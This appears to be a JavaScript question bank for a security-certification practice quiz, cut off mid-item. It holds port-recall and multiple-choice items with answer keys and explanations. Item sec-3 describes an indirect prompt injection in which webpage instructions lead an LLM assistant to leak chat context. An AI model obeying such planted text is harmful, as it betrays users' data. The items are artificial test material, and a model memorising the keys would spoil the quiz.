// Add as many items as you want to each exam array below.
// Make sure every "id" is unique (e.g., "sec-4", "cysa-4", "pen-4").
//
// Two item types are supported:
// 1. type: "recall" -> User types the answer (port, flag, acronym). Use answers: ["636"]
// 2. type: "mc"     -> Multiple choice with optional code/log "snippet"

const QUESTION_BANK = {
  "SY0-801": [
    {
      id: "sec-1",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number for LDAPS (LDAP over TLS/SSL):",
      answers: ["636"],
      explanation: "LDAPS uses TCP port 636 to encrypt directory queries, replacing unencrypted LDAP on port 389."
    },
    {
      id: "sec-2",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port used for SNMP Trap notifications:",
      answers: ["162"],
      explanation: "SNMP agents send asynchronous alerts (traps) to the manager on UDP 162, while polling happens on UDP 161."
    },
    {
      id: "sec-3",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An attacker embeds hidden instructions inside a webpage that an enterprise LLM assistant summarizes, tricking the model into exfiltrating chat context. Which attack is this?",
      options: [
        "Indirect Prompt Injection",
        "Model Inversion",
        "ARP Poisoning",
        "Pass-the-Ticket"
      ],
      answerIndex: 0,
      explanation: "Indirect prompt injection hides malicious instructions inside external data sources that an AI model processes."
    },
     {
      id: "sec-4",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for SSH, SCP, and SFTP:",
      answers: ["22"],
      explanation: "SSH, SCP, and SFTP all operate securely over TCP port 22."
    },
    {
      id: "sec-5",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for RDP (Remote Desktop Protocol):",
      answers: ["3389"],
      explanation: "RDP uses TCP and UDP port 3389 for graphical remote Windows sessions."
    },
    {
      id: "sec-6",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used for Syslog:",
      answers: ["514"],
      explanation: "Standard unencrypted Syslog sends log messages over UDP port 514 (Syslog over TLS uses TCP 6514)."
    },
    {
      id: "sec-7",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for direct SMB file sharing:",
      answers: ["445"],
      explanation: "Modern SMB runs directly over TCP port 445 without needing NetBIOS."
    },
    {
      id: "sec-8",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used by NTP (Network Time Protocol):",
      answers: ["123"],
      explanation: "NTP synchronizes clocks across network devices over UDP port 123 for accurate log correlation."
    },
    {
      id: "sec-9",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used for RADIUS authentication:",
      answers: ["1812"],
      explanation: "RADIUS uses UDP port 1812 for authentication/authorization and UDP 1813 for accounting."
    },
    {
      id: "sec-10",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for TACACS+:",
      answers: ["49"],
      explanation: "TACACS+ uses TCP port 49 and encrypts the entire payload, unlike RADIUS."
    },
    {
      id: "sec-11",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for IMAPS (IMAP over TLS):",
      answers: ["993"],
      explanation: "IMAPS encrypts email retrieval over TCP port 993 (unencrypted IMAP uses port 143)."
    },
    {
      id: "sec-12",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP/UDP port number used for Kerberos authentication:",
      answers: ["88"],
      explanation: "Kerberos ticket-granting requests operate over port 88."
    },
    {
      id: "sec-13",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for Microsoft SQL Server:",
      answers: ["1433"],
      explanation: "Microsoft SQL Server listens on TCP port 1433 by default."
    },
    {
      id: "sec-14",
      domain: "General Security Concepts",
      type: "mc",
      prompt: "A security team places decoy files and fake credentials inside an internal file share to detect lateral movement early. Which control is this?",
      options: [
        "Honeytoken / Deception technology",
        "Data Loss Prevention (DLP)",
        "Mandatory Access Control (MAC)",
        "Network Access Control (NAC)"
      ],
      answerIndex: 0,
      explanation: "Honeytokens are decoy data artifacts designed to trigger an alert the moment an unauthorized actor accesses them."
    },
    {
      id: "sec-15",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "In a Zero Trust architecture, which component evaluates user identity, device posture, and context before granting access to a resource?",
      options: [
        "Policy Decision Point (PDP)",
        "Public Key Infrastructure (PKI)",
        "Border Gateway Protocol (BGP)",
        "RAID Controller"
      ],
      answerIndex: 0,
      explanation: "The Policy Decision Point (PDP) evaluates trust signals and makes the allow/deny decision, while the PEP enforces it."
    },
    {
      id: "sec-16",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which cryptographic property ensures that if a server's long-term private key is compromised in the future, previously captured TLS session traffic cannot be decrypted?",
      options: [
        "Perfect Forward Secrecy (PFS)",
        "Key Escrow",
        "Salting",
        "Security through Obscurity"
      ],
      answerIndex: 0,
      explanation: "Perfect Forward Secrecy uses ephemeral session keys (such as ECDHE) so past sessions remain unreadable even if the server private key leaks."
    },
    {
      id: "sec-17",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker compromises a popular third-party JavaScript library used by hundreds of websites to skim payment data. What type of attack is this?",
      options: [
        "Supply Chain Attack",
        "Watering Hole Attack",
        "ARP Spoofing",
        "Bluesnarfing"
      ],
      answerIndex: 0,
      explanation: "Compromising an upstream software vendor, library, or dependency to infect downstream users is a supply chain attack."
    },
    {
      id: "sec-18",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An attacker intentionally feeds mislabeled samples into an organization's machine learning training pipeline to degrade malware detection accuracy. What is this called?",
      options: [
        "Data Poisoning",
        "Model Extraction",
        "Credential Stuffing",
        "Session Hijacking"
      ],
      answerIndex: 0,
      explanation: "Data poisoning corrupts training data so the resulting AI/ML model makes flawed predictions or misses threats."
    },
    {
      id: "sec-19",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "A user receives dozens of unexpected MFA push notifications at 2:00 AM until they tap 'Approve' just to stop the alerts. Which attack succeeded?",
      options: [
        "MFA Fatigue (Push Bombing)",
        "Pass-the-Hash",
        "Typosquatting",
        "SIM Swapping"
      ],
      answerIndex: 0,
      explanation: "MFA fatigue spams push requests until a user approves one; number matching helps stop this attack."
    },
    {
      id: "sec-20",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which federation standard uses XML-based assertions to enable Single Sign-On (SSO) between an Identity Provider (IdP) and a Service Provider (SP)?",
      options: [
        "SAML 2.0",
        "OAuth 2.0",
        "RADIUS",
        "IKEv2"
      ],
      answerIndex: 0,
      explanation: "SAML (Security Assertion Markup Language) exchanges signed XML tokens for enterprise web SSO."
    },
    {
      id: "sec-21",
      domain: "Network Security",
      type: "mc",
      prompt: "Which switch feature prevents rogue DHCP servers from assigning unauthorized IP addresses or default gateways to clients on a local VLAN?",
      options: [
        "DHCP Snooping",
        "Port Mirroring (SPAN)",
        "802.1Q Trunking",
        "Split Tunneling"
      ],
      answerIndex: 0,
      explanation: "DHCP Snooping designates trusted and untrusted switch ports, dropping DHCP Offer messages from unauthorized ports."
    },
    {
      id: "sec-22",
      domain: "Network Security",
      type: "mc",
      prompt: "Which wireless security standard uses Simultaneous Authentication of Equals (SAE) to protect against offline dictionary attacks?",
      options: [
        "WPA3",
        "WPA2-PSK",
        "WEP",
        "WPS"
      ],
      answerIndex: 0,
      explanation: "WPA3 replaces the WPA2 four-way handshake with SAE (Dragonfly) to prevent offline password cracking."
    },
    {
      id: "sec-23",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which platform automates repetitive incident response workflows—such as isolating an infected host and blocking an IP—via predefined playbooks?",
      options: [
        "SOAR",
        "SIEM",
        "CASB",
        "WAF"
      ],
      answerIndex: 0,
      explanation: "SOAR (Security Orchestration, Automation, and Response) executes automated response playbooks across security tools."
    },
    {
      id: "sec-24",
      domain: "Security Operations",
      type: "mc",
      prompt: "After confirming active ransomware encryption on a production file server, what is the FIRST action an analyst should take?",
      options: [
        "Isolate the host from the network (Containment)",
        "Reimage the server immediately",
        "Delete the ransom note",
        "Run a full vulnerability scan across the subnet"
      ],
      answerIndex: 0,
      explanation: "Containment stops lateral spread to other shares while preserving volatile memory for investigation."
    },
    {
      id: "sec-25",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which metric defines the maximum tolerable duration of downtime after a disruption before unacceptable business impact occurs?",
      options: [
        "RTO (Recovery Time Objective)",
        "RPO (Recovery Point Objective)",
        "MTBF (Mean Time Between Failures)",
        "ALE (Annualized Loss Expectancy)"
      ],
      answerIndex: 0,
      explanation: "RTO measures acceptable downtime duration, whereas RPO measures acceptable data loss measured backward in time."
    },
    {
      id: "sec-26",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "An asset is valued at 100,000 USD, a threat has a 40% Exposure Factor, and it occurs once every 2 years (ARO = 0.5). What is the Annualized Loss Expectancy (ALE)?",
      options: [
        "20,000 USD",
        "40,000 USD",
        "50,000 USD",
        "80,000 USD"
      ],
      answerIndex: 0,
      explanation: "SLE = 100,000 x 0.40 = 40,000 USD. ALE = SLE (40,000) x ARO (0.5) = 20,000 USD."
},
{
id: "sec-27",
domain: "Cryptography",
type: "mc",
prompt: "Which PKI mechanism allows a web server to fetch a timestamped revocation response from a CA and attach it directly to its TLS handshake?",
options: [
"OCSP Stapling",
"Certificate Pinning",
"CRL Distribution",
"Key Stretching"
],
answerIndex: 0,
explanation: "OCSP Stapling reduces latency and improves client privacy by having the server attach its own signed OCSP status."
},
{
id: "sec-28",
domain: "Threats & Vulnerabilities",
type: "mc",
prompt: "An attacker registers 'rnicrosoft.com' (using 'r' and 'n' instead of 'm') to trick users into entering credentials. Which technique is this?",
options: [
"Typosquatting / Homoglyph attack",
"DNS Cache Poisoning",
"Subdomain Takeover",
"Domain Hijacking"
],
answerIndex: 0,
explanation: "Typosquatting and homoglyph attacks use lookalike characters to spoof trusted domain names."
},
    {
      id: "sec-29",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for HTTPS (HTTP over TLS):",
      answers: ["443"],
      explanation: "HTTPS encrypts web traffic using TLS over TCP port 443."
    },
    {
      id: "sec-30",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP/TCP port number used by DNS (Domain Name System):",
      answers: ["53"],
      explanation: "DNS uses UDP port 53 for standard name queries and TCP port 53 for zone transfers and large responses."
    },
    {
      id: "sec-31",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for implicit SMTPS (SMTP over TLS):",
      answers: ["465"],
      explanation: "TCP port 465 is used for implicit SMTPS, while TCP 587 is used for authenticated SMTP submission with STARTTLS."
    },
    {
      id: "sec-32",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for implicit FTPS control connections:",
      answers: ["990"],
      explanation: "Implicit FTPS uses TCP port 990 for control and TCP port 989 for data, distinct from SFTP which uses TCP 22."
    },
    {
      id: "sec-33",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for Telnet (unencrypted remote terminal):",
      answers: ["23"],
      explanation: "Telnet transmits credentials and commands in plaintext over TCP port 23 and should be replaced by SSH (port 22)."
    },
    {
      id: "sec-34",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for POP3S (POP3 over TLS):",
      answers: ["995"],
      explanation: "POP3S encrypts mail retrieval over TCP port 995, replacing plaintext POP3 on port 110."
    },
    {
      id: "sec-35",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for MySQL database connections:",
      answers: ["3306"],
      explanation: "MySQL listens on TCP port 3306 by default."
    },
    {
      id: "sec-36",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for PostgreSQL database connections:",
      answers: ["5432"],
      explanation: "PostgreSQL listens on TCP port 5432 by default."
    },
    {
      id: "sec-37",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used by SNMP for agent polling:",
      answers: ["161"],
      explanation: "SNMP managers poll agents on UDP port 161, while agents send asynchronous traps on UDP port 162."
    },
    {
      id: "sec-38",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for Syslog over TLS:",
      answers: ["6514"],
      explanation: "Syslog over TLS encrypts log transport over TCP port 6514, replacing plaintext UDP 514."
    },
    {
      id: "sec-39",
      domain: "General Security Concepts",
      type: "mc",
      prompt: "Which security principle dictates that users and service accounts should only be granted the minimum permissions required to perform their specific tasks?",
      options: [
        "Least Privilege",
        "Separation of Duties",
        "Defense in Depth",
        "Non-Repudiation"
      ],
      answerIndex: 0,
      explanation: "Least privilege restricts access rights to the bare minimum needed, limiting blast radius if an account is compromised."
    },
    {
      id: "sec-40",
      domain: "General Security Concepts",
      type: "mc",
      prompt: "A bank requires two separate administrators to approve any wire transfer exceeding 50,000 USD so no single insider can commit fraud alone. Which control is this?",
      options: [
        "Separation of Duties (Dual Control)",
        "Job Rotation",
        "Mandatory Vacation",
        "Implicit Deny"
      ],
      answerIndex: 0,
      explanation: "Separation of duties divides critical tasks across multiple individuals to prevent unilateral fraud or error."
    },
    {
      id: "sec-41",
      domain: "General Security Concepts",
      type: "mc",
      prompt: "Which security property guarantees that the sender of a digitally signed message cannot later deny having sent it?",
      options: [
        "Non-Repudiation",
        "Availability",
        "Confidentiality",
        "Obfuscation"
      ],
      answerIndex: 0,
      explanation: "Digital signatures bind a message to the signer's private key, providing cryptographic proof of origin and non-repudiation."
    },
    {
      id: "sec-42",
      domain: "General Security Concepts",
      type: "mc",
      prompt: "Bollards, security guards, and mantrap access control vestibules fall under which category of security controls?",
      options: [
        "Physical Controls",
        "Technical Controls",
        "Administrative Controls",
        "Compensating Controls"
      ],
      answerIndex: 0,
      explanation: "Physical controls are tangible barriers and mechanisms that protect facilities, hardware, and personnel."
    },
    {
      id: "sec-43",
      domain: "General Security Concepts",
      type: "mc",
      prompt: "An organization deploys an EDR agent, a network IDS, and a SIEM alert rule to detect malware execution across endpoints and traffic. Which control function do these serve?",
      options: [
        "Detective Controls",
        "Preventive Controls",
        "Deterrent Controls",
        "Corrective Controls"
      ],
      answerIndex: 0,
      explanation: "Detective controls identify and alert on suspicious or malicious activity during or after it occurs."
    },
    {
      id: "sec-44",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "In a Zero Trust model, what is the role of the Policy Enforcement Point (PEP)?",
      options: [
        "Intercepting access requests and enforcing the allow or deny decision made by the PDP",
        "Issuing X.509 digital certificates to internal servers",
        "Storing hashed user passwords in Active Directory",
        "Scanning source code for buffer overflows"
      ],
      answerIndex: 0,
      explanation: "The PEP sits in the data path, enabling, monitoring, and terminating connections based on commands from the Policy Decision Point."
    },
    {
      id: "sec-45",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "Which network design practice divides a data center into granular security zones so lateral movement between workloads is blocked by default?",
      options: [
        "Microsegmentation",
        "Port Aggregation (LACP)",
        "NAT Overload (PAT)",
        "Anycast Routing"
      ],
      answerIndex: 0,
      explanation: "Microsegmentation enforces fine-grained east-west traffic policies between individual workloads or servers."
    },
    {
      id: "sec-46",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "A high-security research lab physically disconnects its test workstations from the internet and all corporate networks. What is this isolation method called?",
      options: [
        "Air-Gapping",
        "Split Tunneling",
        "SD-WAN",
        "Reverse Proxying"
      ],
      answerIndex: 0,
      explanation: "Air-gapping physically isolates a system or network from any external network connections."
    },
    {
      id: "sec-47",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "Which cloud security service sits between users and cloud applications (SaaS) to enforce DLP policies, visibility, and access controls on shadow IT?",
      options: [
        "CASB (Cloud Access Security Broker)",
        "WAF (Web Application Firewall)",
        "HSM (Hardware Security Module)",
        "SIEM (Security Information and Event Management)"
      ],
      answerIndex: 0,
      explanation: "A CASB acts as a policy enforcement gatekeeper between enterprise users and cloud service providers."
    },
    {
      id: "sec-48",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "Which dedicated hardware appliance tamper-proofs cryptographic keys and offloads high-speed encryption/signing operations?",
      options: [
        "HSM (Hardware Security Module)",
        "TPM (Trusted Platform Module)",
        "NAC (Network Access Control)",
        "KVM Switch"
      ],
      answerIndex: 0,
      explanation: "An HSM is a dedicated network or PCIe appliance built to safeguard and manage cryptographic keys at enterprise scale."
    },
    
     {
      id: "sec-49",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which cryptographic technique adds a unique random value to each password before hashing to defeat precomputed rainbow table attacks?",
      options: [
        "Salting",
        "Key Escrow",
        "Steganography",
        "Tokenization"
      ],
      answerIndex: 0,
      explanation: "Salting ensures identical passwords produce completely different hashes, rendering precomputed rainbow tables useless."
    },
    {
      id: "sec-50",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which password-hashing algorithm is specifically designed to be memory-hard to resist GPU and ASIC cracking attacks?",
      options: [
        "Argon2",
        "SHA-1",
        "MD5",
        "RC4"
      ],
      answerIndex: 0,
      explanation: "Argon2 (specifically Argon2id) uses configurable memory, time, and parallelism costs to slow down hardware-accelerated password cracking."
    },
    {
      id: "sec-51",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which symmetric encryption mode provides both confidentiality and built-in data authentication (AEAD) with high performance?",
      options: [
        "AES-GCM (Galois/Counter Mode)",
        "AES-ECB (Electronic Codebook)",
        "DES-CBC",
        "3DES"
      ],
      answerIndex: 0,
      explanation: "AES-GCM is an Authenticated Encryption with Associated Data (AEAD) mode widely used in TLS 1.3 and IPsec."
    },
    {
      id: "sec-52",
      domain: "Cryptography",
      type: "mc",
      prompt: "Why is Electronic Codebook (ECB) mode considered insecure for encrypting structured data?",
      options: [
        "Identical plaintext blocks encrypt into identical ciphertext blocks, leaking data patterns",
        "It requires an asymmetric private key for every packet",
        "It only supports 40-bit key lengths",
        "It cannot encrypt files larger than 1 KB"
      ],
      answerIndex: 0,
      explanation: "ECB lacks an initialization vector (IV) and diffusion across blocks, leaving patterns visible in the ciphertext."
    },
    {
      id: "sec-53",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which process replaces sensitive credit card numbers in a database with non-sensitive surrogate values while storing the original mapping in a secure vault?",
      options: [
        "Tokenization",
        "Data Masking",
        "Salting",
        "Key Stretching"
      ],
      answerIndex: 0,
      explanation: "Tokenization substitutes sensitive fields with random tokens that have no mathematical relationship to the original value, reducing PCI-DSS scope."
    },
    {
      id: "sec-54",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which hardware chip soldered onto a motherboard securely stores disk encryption keys (like BitLocker) and verifies boot integrity?",
      options: [
        "TPM (Trusted Platform Module)",
        "HSM (Hardware Security Module)",
        "RAID Controller",
        "KVM Switch"
      ],
      answerIndex: 0,
      explanation: "A TPM is an on-board cryptoprocessor that binds encryption keys and platform measurements to a specific physical device."
    },
    {
      id: "sec-55",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which key exchange protocol uses elliptic curves to establish a shared secret over an insecure channel with smaller key sizes than classic Diffie-Hellman?",
      options: [
        "ECDHE (Elliptic Curve Diffie-Hellman Ephemeral)",
        "AES-256",
        "SHA-384",
        "HMAC"
      ],
      answerIndex: 0,
      explanation: "ECDHE provides fast key agreement and Perfect Forward Secrecy using shorter elliptic-curve keys."
    },
    {
      id: "sec-56",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which file format is commonly used to submit a Certificate Signing Request (CSR) to a Certificate Authority in Base64-encoded ASCII text?",
      options: [
        "PEM (.pem / .csr)",
        "PFX (.pfx)",
        "PCAP (.pcap)",
        "ISO (.iso)"
      ],
      answerIndex: 0,
      explanation: "PEM files wrap Base64-encoded certificates or CSRs between BEGIN and END header lines."
    },
    {
      id: "sec-57",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which archival container format bundles both an X.509 certificate AND its corresponding password-protected private key into a single binary file?",
      options: [
        "PKCS#12 (.pfx / .p12)",
        "DER (.der)",
        "CRL (.crl)",
        "TXT (.txt)"
      ],
      answerIndex: 0,
      explanation: "PKCS#12 (.pfx or .p12) packages the public certificate chain together with the encrypted private key for server imports."
    },
    {
      id: "sec-58",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which technique hides a secret payload inside the least significant bits of an image or audio file without altering its visible appearance?",
      options: [
        "Steganography",
        "Data Masking",
        "Hashing",
        "Obfuscation"
      ],
      answerIndex: 0,
      explanation: "Steganography conceals the existence of a message inside a carrier file, unlike encryption which scrambles readable text."
    },
    {
      id: "sec-59",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An attacker queries a public machine learning API thousands of times with crafted inputs to reconstruct a copy of the proprietary model's weights and behavior. Which attack is this?",
      options: [
        "Model Extraction (Model Stealing)",
        "Data Poisoning",
        "ARP Spoofing",
        "DNS Sinkholing"
      ],
      answerIndex: 0,
      explanation: "Model extraction abuses repeated API inference queries to clone a proprietary AI model's functionality."
    },
    {
      id: "sec-60",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An attacker crafts a subtle adversarial sticker on a stop sign that causes an autonomous vision model to classify it as a speed limit sign. What is this attack?",
      options: [
        "Evasion Attack (Adversarial Input)",
        "Model Inversion",
        "SQL Injection",
        "Credential Stuffing"
      ],
      answerIndex: 0,
      explanation: "Evasion attacks manipulate inputs at inference time to fool a trained ML classifier into making a wrong prediction."
    },
    {
      id: "sec-61",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An attacker queries an AI model to infer whether a specific individual's medical record was included in the model's private training dataset. Which privacy attack is this?",
      options: [
        "Membership Inference Attack",
        "Pass-the-Hash",
        "SYN Flood",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "Membership inference exploits model confidence scores to determine if a specific data record was part of the training set."
    },
    {
      id: "sec-62",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker compromises a niche industry forum frequently visited by defense contractors and embeds an exploit kit on the site. Which attack strategy is this?",
      options: [
        "Watering Hole Attack",
        "Vishing",
        "Pretexting",
        "Bluesnarfing"
      ],
      answerIndex: 0,
      explanation: "A watering hole attack infects a legitimate website trusted by a targeted group rather than attacking the group directly."
    },
    {
      id: "sec-63",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker takes over an abandoned cloud storage bucket or SaaS tenant still pointed to by a company's active DNS CNAME record (`https://company.com`). What is this vulnerability?",
      options: [
        "Subdomain Takeover (Dangling DNS)",
        "DNS Cache Poisoning",
        "BGP Hijacking",
        "ARP Spoofing"
      ],
      answerIndex: 0,
      explanation: "When a DNS CNAME points to a deprovisioned external resource, an attacker can claim that resource and serve malicious content under the company's domain."
    },
    {
      id: "sec-64",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker sends forged unsolicited ARP replies on a local LAN segment to map their own MAC address to the default gateway's IP address. What does this enable?",
      options: [
        "On-Path (Man-in-the-Middle) traffic interception",
        "Remote code execution over WAN",
        "SQL database table dropping",
        "Brute-forcing WPA3 SAE"
      ],
      answerIndex: 0,
      explanation: "ARP poisoning corrupts local ARP caches so hosts send gateway traffic through the attacker's machine."
    },
    {
      id: "sec-65",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which network switch security feature validates ARP packets against the DHCP snooping binding database to block ARP spoofing?",
      options: [
        "Dynamic ARP Inspection (DAI)",
        "PortFast",
        "BPDU Guard",
        "802.1X"
      ],
      answerIndex: 0,
      explanation: "DAI inspects incoming ARP packets and drops any whose IP-to-MAC binding does not match trusted DHCP snooping records."
    },
    {
      id: "sec-66",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker exploits a flaw in an application where two threads access and modify a shared file simultaneously between a security check and file execution. What vulnerability is this?",
      options: [
        "Race Condition (TOCTOU - Time-of-Check to Time-of-Use)",
        "Integer Overflow",
        "Cross-Site Request Forgery",
        "Directory Traversal"
      ],
      answerIndex: 0,
      explanation: "A TOCTOU race condition occurs when a resource's state changes between the moment it is verified and the moment it is used."
},
{
id: "sec-67",
domain: "Threats & Vulnerabilities",
type: "mc",
prompt: "An attacker tests a list of username-and-password pairs leaked from a breached third-party website against a banking login portal. What attack is this?",
options: [
"Credential Stuffing",
"Password Spraying",
"Rainbow Table Attack",
"Kerberoasting"
],
answerIndex: 0,
explanation: "Credential stuffing automates testing leaked credential pairs across other sites, exploiting password reuse."
},
{
id: "sec-68",
domain: "Threats & Vulnerabilities",
type: "mc",
prompt: "A user calls the IT help desk claiming to be the VP of Finance locked out of their account while traveling and pressures the technician to bypass verification. Which social engineering principle is being abused?",
options: [
"Authority and Urgency",
"Scarcity",
"Familiarity",
"Consensus"
],
answerIndex: 0,
explanation: "Attackers combine executive authority with artificial urgency to intimidate staff into skipping identity verification procedures."
},
     {
      id: "sec-69",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which authorization framework allows a third-party application to access limited resources on a user's behalf via scoped access tokens without exposing the user's password?",
      options: [
        "OAuth 2.0",
        "LDAP",
        "TACACS+",
        "Kerberos"
      ],
      answerIndex: 0,
      explanation: "OAuth 2.0 delegates scoped API authorization using bearer tokens rather than sharing user credentials."
    },
    {
      id: "sec-70",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which authentication layer built on top of OAuth 2.0 uses JSON Web Tokens (JWT) to verify a user's identity for modern web and mobile apps?",
      options: [
        "OpenID Connect (OIDC)",
        "RADIUS",
        "SAML 1.1",
        "CHAP"
      ],
      answerIndex: 0,
      explanation: "OpenID Connect (OIDC) adds an identity layer with ID tokens (JWTs) on top of OAuth 2.0 authorization."
    },
    {
      id: "sec-71",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which access control model grants permissions based on a user's job function or organizational title rather than assigning rights individually?",
      options: [
        "RBAC (Role-Based Access Control)",
        "DAC (Discretionary Access Control)",
        "MAC (Mandatory Access Control)",
        "ABAC (Attribute-Based Access Control)"
      ],
      answerIndex: 0,
      explanation: "RBAC maps permissions to predefined roles (such as HR Analyst or Network Admin) to simplify access management."
    },
    {
      id: "sec-72",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which access control model evaluates dynamic context—such as user department, device compliance, time of day, and geolocation—before granting access?",
      options: [
        "ABAC (Attribute-Based Access Control)",
        "DAC (Discretionary Access Control)",
        "RBAC (Role-Based Access Control)",
        "Rule-Based Access Control"
      ],
      answerIndex: 0,
      explanation: "ABAC uses boolean policies combining subject, resource, and environmental attributes for fine-grained decisions."
    },
    {
      id: "sec-73",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which access control model enforces strict classification labels (such as Top Secret or Confidential) controlled centrally by the operating system rather than file owners?",
      options: [
        "MAC (Mandatory Access Control)",
        "DAC (Discretionary Access Control)",
        "RBAC (Role-Based Access Control)",
        "PAM (Privileged Access Management)"
      ],
      answerIndex: 0,
      explanation: "MAC enforces system-mandated security labels and clearance levels that individual users cannot override."
    },
    {
      id: "sec-74",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which Privileged Access Management (PAM) practice grants administrative rights only for a short, approved time window and revokes them automatically afterward?",
      options: [
        "Just-in-Time (JIT) Access",
        "Credential Vaulting",
        "Password Rotation",
        "Single Sign-On (SSO)"
      ],
      answerIndex: 0,
      explanation: "JIT access eliminates standing administrative privileges by elevating permissions temporarily on demand."
    },
    {
      id: "sec-75",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which phishing-resistant MFA standard uses public-key cryptography bound to a hardware security key or device biometric authenticator?",
      options: [
        "FIDO2 / WebAuthn (Passkeys)",
        "SMS One-Time Passcode",
        "Voice Call Verification",
        "Security Questions"
      ],
      answerIndex: 0,
      explanation: "FIDO2/WebAuthn binds cryptographic keys to the origin domain, blocking adversary-in-the-middle phishing proxies."
    },
    {
      id: "sec-76",
      domain: "Network Security",
      type: "mc",
      prompt: "Which port-based network access control standard authenticates wired or wireless endpoints using EAP before opening a switch port?",
      options: [
        "IEEE 802.1X",
        "IEEE 802.11r",
        "IEEE 802.3af",
        "IEEE 802.1Q"
      ],
      answerIndex: 0,
      explanation: "802.1X uses a Supplicant, Authenticator (switch/AP), and Authentication Server (RADIUS) to control network port access."
    },
    {
      id: "sec-77",
      domain: "Network Security",
      type: "mc",
      prompt: "Which email authentication DNS record specifies which mail servers are authorized to send email on behalf of a domain?",
      options: [
        "SPF (Sender Policy Framework)",
        "DKIM (DomainKeys Identified Mail)",
        "DMARC",
        "PTR Record"
      ],
      answerIndex: 0,
      explanation: "SPF publishes a TXT record listing authorized sending IP addresses and mail servers for a domain."
    },
    {
      id: "sec-78",
      domain: "Network Security",
      type: "mc",
      prompt: "Which email security protocol attaches a cryptographic signature to outgoing email headers so receiving servers can verify message integrity?",
      options: [
        "DKIM (DomainKeys Identified Mail)",
        "SPF (Sender Policy Framework)",
        "STARTTLS",
        "S/MIME Encryption"
      ],
      answerIndex: 0,
      explanation: "DKIM signs outgoing emails with the domain's private key, verified via a public key published in DNS."
    },
    {
      id: "sec-79",
      domain: "Network Security",
      type: "mc",
      prompt: "Which DNS policy record instructs receiving mail servers how to handle messages that fail SPF or DKIM checks (none, quarantine, or reject) and sends aggregate reports?",
      options: [
        "DMARC",
        "DNSSEC",
        "DANE",
        "CAA"
      ],
      answerIndex: 0,
      explanation: "DMARC ties SPF and DKIM alignment together and enforces quarantine or reject policies against domain spoofing."
    },
    {
      id: "sec-80",
      domain: "Network Security",
      type: "mc",
      prompt: "Which technology adds cryptographic signatures to DNS records to prevent attackers from forging DNS responses via cache poisoning?",
      options: [
        "DNSSEC",
        "DoH (DNS over HTTPS)",
        "DoT (DNS over TLS)",
        "Split-Horizon DNS"
      ],
      answerIndex: 0,
      explanation: "DNSSEC signs DNS zones with RRSIG and DNSKEY records to guarantee origin authenticity and integrity."
    },
    {
      id: "sec-81",
      domain: "Network Security",
      type: "mc",
